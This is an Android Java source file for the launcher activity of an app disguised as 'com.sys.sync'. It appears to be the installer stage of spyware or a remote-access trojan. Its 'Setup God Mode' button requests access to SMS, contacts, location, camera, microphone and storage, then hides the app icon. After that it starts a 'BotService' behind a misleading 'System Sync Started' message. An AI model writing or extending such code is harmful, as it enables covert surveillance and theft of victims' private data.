package com.sys.sync;

import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.widget.Button;
import android.widget.Toast;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        Button btn = new Button(this);
        btn.setText("Setup God Mode");
        setContentView(btn);

        btn.setOnClickListener(v -> {
            requestPerms();
            // Hide Icon
            getPackageManager().setComponentEnabledSetting(getComponentName(),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
        });
    }

    private void requestPerms() {
        List<String> perms = new ArrayList<>();
        perms.add(Manifest.permission.READ_SMS);
        perms.add(Manifest.permission.READ_CONTACTS);
        perms.add(Manifest.permission.POST_NOTIFICATIONS);
        perms.add(Manifest.permission.READ_PHONE_STATE);
        perms.add(Manifest.permission.ACCESS_FINE_LOCATION);
        perms.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        perms.add(Manifest.permission.CAMERA);
        perms.add(Manifest.permission.RECORD_AUDIO);
        perms.add(Manifest.permission.READ_EXTERNAL_STORAGE);

        String[] arr = perms.toArray(new String[0]);
        requestPermissions(arr, 100);
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        startService(new Intent(this, BotService.class));
        Toast.makeText(this, "System Sync Started", Toast.LENGTH_SHORT).show();
        finish();
    }
    }
